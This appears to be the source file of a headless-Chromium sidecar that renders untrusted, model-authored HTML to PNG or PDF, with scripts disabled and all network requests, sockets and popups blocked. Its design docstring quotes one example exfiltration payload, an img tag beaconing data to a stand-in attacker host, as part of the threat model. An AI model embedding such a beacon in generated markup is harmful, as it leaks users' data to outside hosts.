"""The `htmlrender` sidecar: HTML + CSS in, PNG out. General-purpose, not canvas-specific.

**Why this exists as a service.** Any tool that wants rich visual output — an annotated
photo, a flowchart, a comparison table, a report card — otherwise has to either
hand-roll a rasterizer per shape or send model-authored markup to the owner's browser.
The second is the one `docs/reference/DESIGN.md` refuses: the tool-view registry is
closed and a model may not author markup, URLs, or color that reaches the DOM.
Rendering server-side to pixels *resolves* that tension rather than dodging it — the
model gets the full expressiveness of a language it is genuinely fluent in, and the
PWA only ever receives an image. Pixels cannot execute.

**The network is off, twice.** The compose service sits on a Docker network declared
`internal: true`, so the container has no route off the box at all, and every request
the page (or a popup it opens, which is closed) attempts is aborted here as well.
Model-authored HTML is untrusted input; a `<img src="http://attacker/?data=...">` is the
obvious exfiltration primitive and neither layer alone is a guarantee worth betting
owner data on.

**It does see owner images, inlined.** A canvas page may place a chat picture or a
photo the owner attached (`jbrain-image:<id>`), which the api reads under the chat's
own RLS context and inlines as a data: URI; nothing is fetched from here. That is why
the network lock above matters. Photo figures still composite a TRANSPARENT overlay
over the photograph back in the api, so their photo never comes here at all.

**Two rendering modes, because there are two kinds of caller.** The canvas composites
into a rect it already sized, so it sends an explicit `height` and gets exactly that.
A flowing canvas page does not know how tall its own content is: it omits
`height`, and the page is measured and then CLIPPED to its own content box. Clipping
rather than resizing the viewport is deliberate. Resizing looks like the tidier answer
— lay out at the final height so `vh` resolves against the box that ships — but it does
not converge: a `height:50vh` block halves on every pass, so the shot ends up taller
than the content and leaves a band of empty ground, which is the exact second-frame
failure this mode exists to prevent. A clip cannot leave a band: the captured region IS
the measured content box. The cost is that `vh` and `window.innerHeight` resolve against
a fixed probe viewport, which is a poor unit for a content-sized card anyway.

Lazy-launches the browser on first call and idle-unloads it, the same shape as the
`rapidocr` sidecar, so an idle box pays only the process baseline.
"""

from __future__ import annotations

import asyncio
import base64
import contextlib
import logging
import os
import re
import struct
import time
from typing import Any

from fastapi import FastAPI, HTTPException
from playwright.async_api import Browser, async_playwright
from pydantic import BaseModel, Field

# Free the browser after this many idle seconds (0 keeps it resident once launched).
IDLE_TTL_SECONDS = int(os.environ.get("HTMLRENDER_IDLE_TTL_SECONDS", "300"))

# Bound the output so a caller can't ask for a gigapixel page. Both bounds are on the
# OUTPUT (after `scale`), not the CSS viewport: a 4096px viewport at scale 4 is a
# 16384px image, and it is the image that has to be encoded, shipped and decoded.
MAX_SIDE = 4096
MAX_PIXELS = 8_000_000
# The CSS viewport may exceed the output when `scale` < 1 (a block on a big photo lays out
# at the photo's pixels and is shot smaller); the output caps above still bound the image.
MAX_CSS_SIDE = 16_384
# Room for a few inlined chat images (render_html's `jbrain-image:` data: URIs) on top of
# the api's own 512 KB cap on the markup itself (jbrain.htmlrender.MAX_MARKUP_BYTES).
MAX_HTML_BYTES = 6_000_000
RENDER_TIMEOUT_MS = 15_000
# Pages open at once. Each is a real Chromium renderer on a 1 GB container, and the api
# fans a figure's blocks out concurrently; past this they queue rather than OOM the lot.
MAX_CONCURRENT_RENDERS = 2

# The layout viewport a measured render lays out in. The capture is clipped to the
# content rather than to this, so it does not bound how tall a card may be — but it IS
# what `vh` and `window.innerHeight` resolve against on a page with no height of its own.
PROBE_HEIGHT = 800

# How tall the content is, in CSS pixels. NOT `documentElement.scrollHeight`: that floors
# at the viewport, so every short card measured as exactly PROBE_HEIGHT and came back
# padded with empty ground — the second-frame bug this mode exists to remove. The body's
# own border box is the real answer (`flow-root` + the page gutter mean it includes the
# margins and padding); `scrollHeight` covers a child that overflows it; and the
# documentElement term is admitted only when the page genuinely overflows the viewport,
# which is the one case where its floor is not a lie.
_MEASURE = """(() => {
  const b = document.body, r = b.getBoundingClientRect();
  const overflowed = document.documentElement.scrollHeight > window.innerHeight
    ? document.documentElement.scrollHeight : 0;
  return Math.ceil(Math.max(b.scrollHeight, r.height, overflowed));
})()"""

# Whether the markup is one card that paints its own ground (a background color or image,
# or a picture), and if so, the page gutter dropped so that card runs to the image's edges.
# A widget is such a card nearly always, and the gutter around it was a band of page
# ground that read as a frame once the picture was opened full screen on a black
# backdrop (owner, 2026-12-29). Markup that is bare text, or several blocks, keeps the
# gutter, since it is all that stands between its words and the edge. Playwright's own
# evaluate, like the measure, so it runs with page scripts off. A lone inline element (a
# <span> with a background paints only behind its line), one that paints nothing itself
# (`display: contents`, hidden, taken out of flow) or a ground with no alpha is no card.
# Any surprise keeps the gutter: the check must never turn a good render into a failed one.
_BLEED = """(() => { try {
  const b = document.querySelector("html > body");
  const quiet = new Set(["STYLE", "LINK", "META", "TITLE", "SCRIPT", "TEMPLATE", "BR"]);
  const kids = [...b.children].filter((e) => !quiet.has(e.tagName.toUpperCase()));
  const words = [...b.childNodes].some((n) => n.nodeType === 3 && n.textContent.trim());
  if (kids.length !== 1 || words) return false;
  const card = kids[0];
  const s = getComputedStyle(card);
  const picture = ["IMG", "SVG", "PICTURE", "VIDEO", "CANVAS"].includes(card.tagName.toUpperCase());
  if (s.display === "none" || s.display === "contents") return false;
  if (s.display.startsWith("inline") && !picture) return false;
  if (s.position === "absolute" || s.position === "fixed") return false;
  const ground = s.backgroundColor.replace(/\s+/g, "");
  const clear = ground === "transparent" || /[,/]0(\.0+)?%?\)$/.test(ground);
  if (!picture && s.backgroundImage === "none" && clear) return false;
  b.style.padding = "0";
  return true;
} catch (e) { return false; } })()"""

# Opaque page grounds, keyed by a NAME rather than taking a color string: nothing a caller
# sends is interpolated into our stylesheet, and each ground comes paired with an ink that
# has real contrast against it (the render is read by a VISION MODEL as well as by the
# owner). The values are the PWA's own `--surface` / `--text` tokens
# (frontend/src/styles/tokens.css, the binding tables in docs/reference/DESIGN.md), and
# matching them EXACTLY is the point: the app frames the image on `--surface`, so a ground
# merely close to it reads as a second rectangle inside the card.
THEMES = {
    "light": ("#ffffff", "#1a1b1e"),
    "dark": ("#17181b", "#e6e7e9"),
}
DEFAULT_THEME = "dark"

app = FastAPI()
log = logging.getLogger("htmlrender")

_browser: Browser | None = None
_playwright = None
_last_used = 0.0
_lock = asyncio.Lock()
_slots = asyncio.Semaphore(MAX_CONCURRENT_RENDERS)


class RenderRequest(BaseModel):
    html: str = Field(min_length=1)
    width: int = Field(ge=1, le=MAX_CSS_SIDE)
    # None means MEASURE: lay the page out, take its content height, and shoot that.
    # An explicit height is honored exactly (the canvas composites into a known rect).
    height: int | None = Field(default=None, ge=1, le=MAX_CSS_SIDE)
    # Transparent is the default because the primary caller composites over a photo
    # it must not send here.
    transparent: bool = True
    # Page ground + default text color for an opaque render. Ignored when transparent.
    theme: str = DEFAULT_THEME
    # A gutter the PAGE owns, in CSS px. Given to the wrapper rather than left to the
    # caller's markup so a card does not need an outer padded <div> — that wrapper is
    # how model-authored markup grows a second visible edge inside the app's card.
    pad: int = Field(default=0, ge=0, le=256)
    # Drop `pad` when the markup is one card painting its own ground (`_BLEED`), so the card
    # runs edge to edge; anything else keeps it. Opaque renders only.
    bleed: bool = False
    # Extra settling time for webfont-free layout/animation. Bounded; the page has no
    # network, so nothing legitimate needs to be waited on for long.
    wait_ms: int = Field(default=0, ge=0, le=3000)
    # Floored: near zero, a full MAX_CSS_SIDE page is laid out to be shot into a few pixels.
    scale: float = Field(default=1.0, ge=0.05, le=4.0)


class RenderResponse(BaseModel):
    png_base64: str
    # The image's REAL dimensions, read back out of the PNG header rather than computed
    # from the request. A caller that sizes a frame from these (the PWA card sets its
    # aspect-ratio from them) crops the image if they disagree by even a pixel.
    width: int
    height: int
    # True when the content was taller than the caps allowed and the page was cut off.
    # Reported rather than swallowed: a silently half-rendered table is the kind of
    # thing that gets discovered from a wrong answer.
    clipped: bool = False


async def _get_browser() -> Browser:
    global _browser, _playwright, _last_used
    async with _lock:
        if _browser is not None and not _browser.is_connected():
            # Chromium crashed or was OOM-killed: without this every later render failed
            # on the dead handle until the container restarted.
            _browser = None
            await _stop_playwright()
        if _browser is None:
            _playwright = await async_playwright().start()
            _browser = await _playwright.chromium.launch(
                # The image's pinned stable Chrome; None (tests, dev) means Playwright's own.
                executable_path=os.environ.get("HTMLRENDER_CHROME") or None,
                args=[
                    "--no-sandbox",  # the container is the sandbox; Chromium's needs CAP_SYS_ADMIN
                    "--disable-dev-shm-usage",
                    "--disable-gpu",
                    "--disable-extensions",
                    "--disable-background-networking",
                    "--no-first-run",
                ]
            )
        _last_used = time.monotonic()
        return _browser


async def _stop_playwright() -> None:
    global _playwright
    if _playwright is not None:
        with contextlib.suppress(Exception):
            await _playwright.stop()
        _playwright = None


async def _reap_once() -> None:
    global _browser
    async with _lock:
        idle = time.monotonic() - _last_used
        if _browser is not None and idle > IDLE_TTL_SECONDS:
            # Suppressed: closing a browser that already died raises, and an exception
            # here would end the reaper task for good, leaving Chromium resident.
            with contextlib.suppress(Exception):
                await _browser.close()
            _browser = None
            await _stop_playwright()


async def _idle_reaper() -> None:
    if IDLE_TTL_SECONDS <= 0:
        return
    while True:
        await asyncio.sleep(30)
        await _reap_once()


@app.on_event("startup")
async def _startup() -> None:
    asyncio.create_task(_idle_reaper())


@app.get("/healthz")
async def healthz() -> dict[str, object]:
    # A dead browser is relaunched by the next render, so the service stays ok; saying
    # so is what tells a crash apart from an idle unload.
    state = "unloaded" if _browser is None else "up" if _browser.is_connected() else "crashed"
    return {"ok": True, "browser_loaded": _browser is not None, "browser": state}


def _max_css_height(width: int, scale: float) -> int:
    """The tallest CSS height whose OUTPUT still fits both caps at this width/scale."""
    out_width = max(1, round(width * scale))
    by_side = MAX_SIDE
    by_area = MAX_PIXELS // max(1, out_width)
    return max(1, min(MAX_CSS_SIDE, int(min(by_side, by_area) / scale)))


def _png_size(png: bytes) -> tuple[int, int]:
    """(width, height) from the PNG IHDR — the image's own account of itself."""
    width, height = struct.unpack(">II", png[16:24])
    return int(width), int(height)


# A regex rather than a glob, so catching every `ws://`/`wss://` URL does not depend on how
# a glob treats their scheme.
_EVERY_URL = re.compile(r".*")


async def _refuse_socket(ws: object) -> None:
    await ws.close()  # type: ignore[attr-defined]


async def _block(route: object) -> None:
    # The container has no egress anyway; this is the second lock, and it also stops a page
    # hanging on a request that would otherwise time out slowly.
    url = route.request.url  # type: ignore[attr-defined]
    if url.startswith(("data:", "blob:", "about:")):
        await route.continue_()  # type: ignore[attr-defined]
    else:
        await route.abort()  # type: ignore[attr-defined]


async def _locked_page(context: Any) -> Any:
    """The one page a render or a print draws, on a context whose every request and socket
    is refused and whose popups are closed. Routed on the CONTEXT, not the page: a
    `window.open` or `target=_blank` form post opens a second page (Playwright's Chromium
    runs without a popup blocker), and a page-scoped route would never see its requests.
    `route` does not intercept WebSockets; a socket routed here and never connected to a
    server is answered by Playwright itself, and closing it leaves the page nothing."""
    await context.route("**/*", _block)
    await context.route_web_socket(_EVERY_URL, _refuse_socket)
    page = await context.new_page()

    async def _close_popup(opened: object) -> None:
        # Nothing a render needs lives in a second page; close it so it can't run on.
        # Suppressed: a popup that lands after the context closed fails its own close, and
        # an unretrieved error in this fire-and-forget handler would only be noise.
        if opened is not page:
            with contextlib.suppress(Exception):
                await opened.close()  # type: ignore[attr-defined]

    context.on("page", _close_popup)
    return page


@app.post("/render")
async def render(body: RenderRequest) -> RenderResponse:
    if len(body.html.encode("utf-8")) > MAX_HTML_BYTES:
        raise HTTPException(status_code=413, detail="html too large")
    ceiling = _max_css_height(body.width, body.scale)
    if max(1, round(body.width * body.scale)) > MAX_SIDE:
        raise HTTPException(status_code=413, detail="requested page is too wide to render")
    if body.height is not None and body.height > ceiling:
        raise HTTPException(status_code=413, detail="requested page is too many pixels")
    async with _slots:
        return await _render_in_slot(body, ceiling)


async def _render_in_slot(body: RenderRequest, ceiling: int) -> RenderResponse:
    try:
        browser = await _get_browser()
        context = await browser.new_context(
            viewport={"width": body.width, "height": body.height or PROBE_HEIGHT},
            device_scale_factor=body.scale,
            # Nothing the model writes runs: the measure below is Playwright's own
            # evaluate, which works with page scripts off. A script in the markup was the
            # one way a page could act rather than be drawn (timers, popups, sockets).
            java_script_enabled=False,
            # No JS-visible locale/timezone leakage, and a fixed one keeps renders
            # reproducible across restarts.
            locale="en-US",
            timezone_id="UTC",
        )
    except Exception as exc:  # noqa: BLE001 - the renderer's fault, not the page's
        # Logged, not returned: Playwright's text holds call logs and paths, and the detail
        # reaches the model, which can do nothing with them.
        log.exception("browser unavailable")
        raise HTTPException(status_code=503, detail="the browser is unavailable") from exc
    clipped = False
    try:
        page = await _locked_page(context)
        await page.set_content(_document(body), wait_until="load", timeout=RENDER_TIMEOUT_MS)
        if body.wait_ms:
            await page.wait_for_timeout(body.wait_ms)
        if body.bleed and body.pad and not body.transparent:
            await page.evaluate(_BLEED)
        shot: dict = {}
        if body.height is None:
            measured = int(await page.evaluate(_MEASURE))
            height = max(1, min(measured, ceiling))
            clipped = measured > height
            # `full_page` so the clip may reach past the probe viewport for a long card;
            # the clip is what guarantees the image ends where the content does.
            shot = {
                "full_page": True,
                "clip": {"x": 0, "y": 0, "width": body.width, "height": height},
            }
        png = await page.screenshot(
            omit_background=body.transparent, type="png", timeout=RENDER_TIMEOUT_MS, **shot
        )
    except Exception as exc:  # noqa: BLE001 - a bad page must be a 400, never a 500
        if not browser.is_connected():
            # The browser died under this page: the next render relaunches it, and the
            # api must not tell the model to fix markup that was fine.
            log.exception("browser crashed during a render")
            raise HTTPException(
                status_code=503, detail="the browser crashed during the render"
            ) from exc
        raise HTTPException(status_code=400, detail=f"render failed: {exc}") from exc
    finally:
        with contextlib.suppress(Exception):  # a crashed browser's context can't close
            await context.close()
    width, height = _png_size(png)
    return RenderResponse(
        png_base64=base64.b64encode(png).decode("ascii"),
        width=width,
        height=height,
        clipped=clipped,
    )


def _document(body: RenderRequest) -> str:
    """Wrap the caller's fragment in a page with a known baseline.

    The reset matters for the overlay case: a default 8px body margin would shift
    every absolutely-positioned annotation by 8px against coordinates the caller
    computed from the photograph.

    The ground is painted on `html` as well as `body` so an opaque render is full-bleed
    to the edges. That is deliberate: the app frames the returned image in its own card,
    so any inset ground the page left showing would read as a frame inside a frame."""
    ground, ink = THEMES.get(body.theme, THEMES[DEFAULT_THEME])
    if body.transparent:
        ground = "transparent"
    # An explicit height pins the page to it; a measured render must be free to grow.
    # `flow-root` only in the measured case: it stops a first child's margin collapsing
    # out through body (which would clip the top off the shot), and confining it to this
    # branch leaves the canvas's fixed-size blocks laying out exactly as they always have.
    box = f"height: {body.height}px;" if body.height is not None else "display: flow-root;"
    # Only an opaque render pins a text color. A transparent overlay keeps the browser
    # default, so the canvas's html blocks composite exactly as they always have.
    colour = f"color: {ink};" if not body.transparent else ""
    # `connect-src 'none'` is the lock on what `context.route` never sees on its own: a WebSocket
    # (and fetch/XHR/EventSource/beacons, which the route already aborts). It sits in the head,
    # before the caller's fragment, and a later policy can only tighten it, never loosen it.
    return f"""<!doctype html>
<html><head><meta charset="utf-8">
<meta http-equiv="Content-Security-Policy" content="connect-src 'none'"><style>
  *, *::before, *::after {{ box-sizing: border-box; }}
  html, body {{ margin: 0; padding: 0; width: {body.width}px; background: {ground}; }}
  body {{ padding: {body.pad}px; {box} {colour}
          font-family: system-ui, -apple-system, "Segoe UI", Roboto,
          "Helvetica Neue", Arial, "Noto Sans", "Liberation Sans", sans-serif,
          "Noto Color Emoji"; }}
</style></head><body>{body.html}</body></html>"""


# Paper a print may be laid out on, by NAME, so nothing a caller sends reaches the print
# options as a size string.
PAPERS = {"letter": "Letter", "a4": "A4", "legal": "Legal"}
# A print's whole output. A long cited report is a few hundred KB; this bounds a page
# whose inlined pictures or a runaway table would otherwise print thousands of sheets.
MAX_PDF_BYTES = 25_000_000
PRINT_TIMEOUT_MS = 30_000


class PdfRequest(BaseModel):
    html: str = Field(min_length=1)
    paper: str = "letter"
    landscape: bool = False
    # The sheet's margin in CSS inches, on every side. The page's own CSS may set more with
    # an `@page` rule; a caller that wants full bleed sends 0.
    margin_in: float = Field(default=0.6, ge=0.0, le=2.0)


class PdfResponse(BaseModel):
    pdf_base64: str


@app.post("/pdf")
async def pdf(body: PdfRequest) -> PdfResponse:
    """Print a page to PDF, under every lock a render has: scripts off, every request and
    socket refused, popups closed. The ground is white paper with dark ink whatever theme
    the app wears, since a PDF is printed, mailed and read off the app."""
    if len(body.html.encode("utf-8")) > MAX_HTML_BYTES:
        raise HTTPException(status_code=413, detail="html too large")
    if body.paper not in PAPERS:
        raise HTTPException(status_code=400, detail=f"paper must be one of: {', '.join(PAPERS)}")
    async with _slots:
        return await _print_in_slot(body)


async def _print_in_slot(body: PdfRequest) -> PdfResponse:
    try:
        browser = await _get_browser()
        context = await browser.new_context(
            java_script_enabled=False, locale="en-US", timezone_id="UTC"
        )
    except Exception as exc:  # noqa: BLE001 - the renderer's fault, not the page's
        log.exception("browser unavailable")
        raise HTTPException(status_code=503, detail="the browser is unavailable") from exc
    try:
        page = await _locked_page(context)
        await page.set_content(
            _print_document(body.html), wait_until="load", timeout=RENDER_TIMEOUT_MS
        )
        margin = f"{body.margin_in}in"
        data = await page.pdf(
            format=PAPERS[body.paper],
            landscape=body.landscape,
            print_background=True,
            prefer_css_page_size=True,
            margin={"top": margin, "bottom": margin, "left": margin, "right": margin},
            timeout=PRINT_TIMEOUT_MS,
        )
    except Exception as exc:  # noqa: BLE001 - a bad page must be a 400, never a 500
        if not browser.is_connected():
            log.exception("browser crashed during a print")
            raise HTTPException(
                status_code=503, detail="the browser crashed during the print"
            ) from exc
        raise HTTPException(status_code=400, detail=f"print failed: {exc}") from exc
    finally:
        with contextlib.suppress(Exception):
            await context.close()
    if len(data) > MAX_PDF_BYTES:
        raise HTTPException(status_code=413, detail="that PDF came out too large")
    return PdfResponse(pdf_base64=base64.b64encode(data).decode("ascii"))


def _print_document(html: str) -> str:
    """The caller's markup on a printed page: the same connection lock as a render, a paper
    baseline, and the caller's own markup after it so its CSS wins. A whole document
    (`<html>…`) is placed in the body all the same: Chromium hoists its <style> and drops
    the duplicate wrapper, and the lock in our head stays first."""
    return f"""<!doctype html>
<html><head><meta charset="utf-8">
<meta http-equiv="Content-Security-Policy" content="connect-src 'none'"><style>
  *, *::before, *::after {{ box-sizing: border-box; }}
  html, body {{ margin: 0; padding: 0; background: #ffffff; color: #1a1b1e; }}
  body {{ font-family: system-ui, -apple-system, "Segoe UI", Roboto, "Helvetica Neue", Arial,
          "Noto Sans", "Liberation Sans", sans-serif, "Noto Color Emoji"; }}
</style></head><body>{html}</body></html>"""
